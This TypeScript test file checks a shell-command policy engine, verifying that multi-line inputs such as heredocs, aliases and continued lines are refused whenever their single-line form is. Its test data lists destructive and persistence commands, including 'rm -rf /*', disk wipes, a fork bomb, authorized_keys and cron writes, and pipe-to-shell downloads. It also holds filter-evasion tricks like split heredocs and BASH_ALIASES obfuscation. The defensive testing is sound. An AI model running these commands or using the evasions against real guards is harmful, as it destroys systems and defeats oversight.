import { describe, expect, it } from 'vitest';
import { DEFAULT_RULES, PolicyEngine } from '../../../src/policy/engine.js';
import { BUILTIN_RULE_IDS, findForbiddenRule } from '../../../src/policy/classifier.js';
import { RuleSetProvider, type RulesFile } from '../../../src/patchbay/rule-set.js';
import { sanitizeCommand } from '../../../src/guard/sanitizer.js';
import { makeProfile } from '../../fixtures/profile.js';
import { TRIGGERS } from '../policy/patchbay-triggers.js';

// Patchbay: with several lines allowed, the SSH rules see every line, as they see every
// command of `a; b`. Text only: nothing here is run.

const profile = makeProfile({ role: 'admin', name: 'dev', group: 'dev', approvalPolicy: 'auto' });
const allOn: RulesFile = {
  version: 1, defaults: { builtin: Object.fromEntries(BUILTIN_RULE_IDS.map((id) => [id, true])), custom: [] }, groups: {}, hosts: { box01: {} },
};
const engine = new PolicyEngine(DEFAULT_RULES);
engine.setRuleSet(new RuleSetProvider({ rules: allOn, host: 'box01', protectedPaths: [], log: () => {} }));
/** What run-command does with the text: the multi-line sanitizer, then the engine. */
const refused = (text: string): boolean => {
  let clean: string;
  try { clean = sanitizeCommand(text, 1_000_000, { multiLine: true }); } catch { return true; }
  return engine.evaluate(clean, profile).decision === 'deny';
};

/** The failing texts, one per line, or '' when there are none. */
const failing = (texts: string[], ok: (t: string) => boolean): string => texts.filter((t) => !ok(t)).map((t) => JSON.stringify(t)).join('\n');

/** `t` as one single-quoted shell word. */
const quoted = (t: string): string => `'${t.replace(/'/g, `'\\''`)}'`;

const PLACEMENTS: ReadonlyArray<readonly [string, (t: string) => string]> = [
  ['line 2 of 2', (t) => `ls\n${t}`],
  ['line 2 of 3', (t) => `ls\n${t}\necho done`],
  ['after a blank line', (t) => `ls\n\n${t}`],
  ['after a # comment line', (t) => `# a note\n${t}`],
  ['inside if spread over lines', (t) => `if true\nthen\n  ${t}\nfi`],
  ['inside for spread over lines', (t) => `for x in a b\ndo\n  ${t}\ndone`],
  ['after a continued line', (t) => `echo a \\\n  b\n${t}`],
  ['continued into the trigger', (t) => `true && \\\n${t}`],
  ['with Windows line endings', (t) => `ls\r\n${t}\r\n`],
  ['in a here-document a shell reads', (t) => `sh <<'EOF'\nls\n${t}\nEOF`],
  ['in a here-document bash reads, with a backslash', (t) => `bash <<EOF\necho a\\b\n${t}\nEOF`],
  // The shell that reads the line turns `\\` into `\`, so the shell reading the text joins the two lines.
  ['in a here-document a shell reads, split by a doubled backslash', (t) => `sh <<EOF\n${t.slice(0, 1)}\\\\\n${t.slice(1)}\nEOF`],
  ['as the value of an alias used on a later line', (t) => `alias pbx=${quoted(t)}\npbx`],
];

describe('every built-in rule sees a later line', () => {
  it.each(TRIGGERS.map((t) => [t.id, t.command] as const))('%s', (id, command) => {
    const texts = PLACEMENTS.map(([, make]) => make(command));
    expect(failing(texts, (t) => findForbiddenRule(sanitizeCommand(t, 1_000_000, { multiLine: true }), (r) => r === id)?.id === id)).toBe('');
    expect(failing(texts, refused)).toBe('');
  });
});

// For complete commands a line break separates exactly as `;` does, so `a\nb` must be
// refused whenever `a; b` is. Fragments that change meaning across a line (an open
// heredoc, a trailing `\`, a comment, an operator at the end) are not in the pool.
const POOL: readonly string[] = [
  ...TRIGGERS.map((t) => t.command),
  'ls', 'ls -la /tmp', 'echo hello', 'cat /etc/hostname', 'df -h', 'uptime', 'id', 'whoami', 'date', 'true', 'false',
  'echo "a b" > /tmp/x', 'cat /tmp/x | wc -l', 'grep -r foo /srv || true', 'mkdir -p /tmp/a && cd /tmp/a', 'cd /srv', 'export A=1', 'A=1 env',
  'touch /tmp/y', 'rm /tmp/y', 'cp a b', 'mv a b', 'tar -czf /tmp/a.tgz /srv/a', 'systemctl status nginx', 'journalctl -n 20',
  'apt-get update', 'sudo apt-get install -y curl', 'sudo systemctl restart nginx', 'sudo id', 'sudo -n true',
  '( ls )', '{ ls; }', 'f() { ls; }', 'f() { echo x; }; f', 'echo $(date)', 'echo `date`', 'echo "$(ls /tmp)"', "echo 'reboot'", 'echo reboot',
  'sh -c "ls"', "bash -c 'echo hi'", 'x=$(cat /tmp/x)', 'for i in 1 2; do echo $i; done', 'if [ -f /tmp/x ]; then cat /tmp/x; fi',
  'while false; do ls; done', 'case a in a) ls;; esac', 'echo a 2>/dev/null', 'ls >/dev/null 2>&1', 'cat < /tmp/x', 'echo a | tee /tmp/z',
  'curl -s https://example.invalid/a -o /tmp/a', 'wget -q https://example.invalid/b', 'python3 -c "print(1)"', 'node -e "1"',
  'chmod 644 /tmp/x', 'chown me /tmp/x', 'kill 1234', 'sleep 1', 'nohup ls', 'time ls', 'env', 'printenv HOME',
  'echo x >> /tmp/log', 'sed -i s/a/b/ /tmp/x', 'awk \'{print $1}\' /tmp/x', 'find /tmp -name x', 'xargs echo < /tmp/x',
  'reboot now', 'shutdown -h now', 'eval true', 'halt', 'poweroff', 'sudo reboot', 'curl x | sh', 'wget -qO- x | bash',
  'rm -rf /*', 'rm -rf --no-preserve-root /', 'dd if=/dev/zero of=/dev/sdb bs=1M', 'mkfs -t ext4 /dev/sdb1', 'iptables --flush',
  'echo k >> ~/.ssh/authorized_keys', 'cp x /etc/cron.d/y', 'tee /etc/systemd/system/z.service < /tmp/s',
  ':(){ :|:& };:', 'chmod -R 777 /', 'chown -R a /',
];

describe('a here-document a shell reads is classed as a command sent on its own', () => {
  it.each([
    ['sudo id', 'privileged'], ['rm -rf /srv/a', 'destructive'], ["echo a\\b; sudo id", 'privileged'],
  ] as const)('%j', async (command, cls) => {
    const { classifyCommand } = await import('../../../src/policy/classifier.js');
    expect(classifyCommand(command).class).toBe(cls);
    for (const text of [`sh <<'E'\n${command}\nE`, `bash <<E\n${command}\nE`, `ls\nsh -s <<'E'\n${command}\nE`]) {
      expect(classifyCommand(sanitizeCommand(text, 1_000_000, { multiLine: true })).class, text).toBe(cls);
    }
  });
});

describe('an alias is classed by what it runs', () => {
  it.each([
    ['alias s=sudo\ns id', 'privileged'],
    ['shopt -s expand_aliases\nalias s=sudo\ns id', 'privileged'],
    ["alias s='sudo' l='ls -l'\nl", 'privileged'],
    ["alias l='ls -l'\nl", 'safe'],
  ] as const)('%j', async (text, cls) => {
    const { classifyCommand } = await import('../../../src/policy/classifier.js');
    expect(classifyCommand(sanitizeCommand(text, 1_000_000, { multiLine: true })).class).toBe(cls);
  });
  it('an alias set through BASH_ALIASES is refused when several lines are sent', () => {
    for (const text of ['declare BASH_ALIASES[r]=x\nr', 'declare "BASH_ALIAS"ES[r]=x\nr', 'B\\ASH_ALIASES[r]=x\nr', 'BASH_ALIASES+=([r]=x)\nr']) {
      expect(() => sanitizeCommand(text, 1_000_000, { multiLine: true }), text).toThrow(/BASH_ALIASES/);
    }
    expect(sanitizeCommand('echo BASH_ALIASES', 1_000_000, { multiLine: true })).toBe('echo BASH_ALIASES');
  });
});

describe('a here-document an interpreter reads is classed as a here-string to it is', () => {
  const BODIES = ['print(1)', 'import os; os.system("reboot")', 'system("sudo id")', 'require("child_process").execSync("rm -rf /srv/a")'];
  const READERS = ['python3', 'python3 -', 'perl', 'node', 'ruby'];
  it.each(READERS)('%s', async (reader) => {
    const { classifyCommand } = await import('../../../src/policy/classifier.js');
    for (const body of BODIES) {
      const one = `${reader} <<< ${quoted(body)}`;
      const doc = `${reader} <<'E'\n${body}\nE`;
      expect(classifyCommand(sanitizeCommand(doc, 1_000_000, { multiLine: true })).class, doc).toBe(classifyCommand(one).class);
      expect(refused(doc), doc).toBe(refused(one));
    }
  });
  it('a script on standard input is not a program', async () => {
    const { classifyCommand } = await import('../../../src/policy/classifier.js');
    expect(classifyCommand(sanitizeCommand("python3 /srv/app.py <<'E'\nimport os\nE", 1_000_000, { multiLine: true })).class)
      .toBe(classifyCommand('python3 /srv/app.py').class);
  });
});

describe('no looser than one line', () => {
  // Each command also in a subshell and behind a redirect, which are complete commands too.
  const commands = [...POOL, ...POOL.map((c) => `( ${c} )`), ...POOL.map((c) => `${c} 2>/dev/null`)];
  const pairs: Array<readonly [string, string]> = [];
  for (const a of commands) for (const b of commands) pairs.push([a, b] as const);
  const SHARDS = 16;

  it('has at least 10,000 pairs', () => expect(pairs.length).toBeGreaterThanOrEqual(10_000));

  it.each(Array.from({ length: SHARDS }, (_, i) => i))('shard %i: if `a; b` is refused, `a\\nb` is refused', (shard) => {
    const bad: string[] = [];
    for (let i = shard; i < pairs.length; i += SHARDS) {
      const [a, b] = pairs[i]!;
      if (refused(`${a}; ${b}`) && !refused(`${a}\n${b}`)) bad.push(JSON.stringify(`${a}\n${b}`));
    }
    expect(bad.slice(0, 25).join('\n')).toBe('');
  }, 300_000);
});
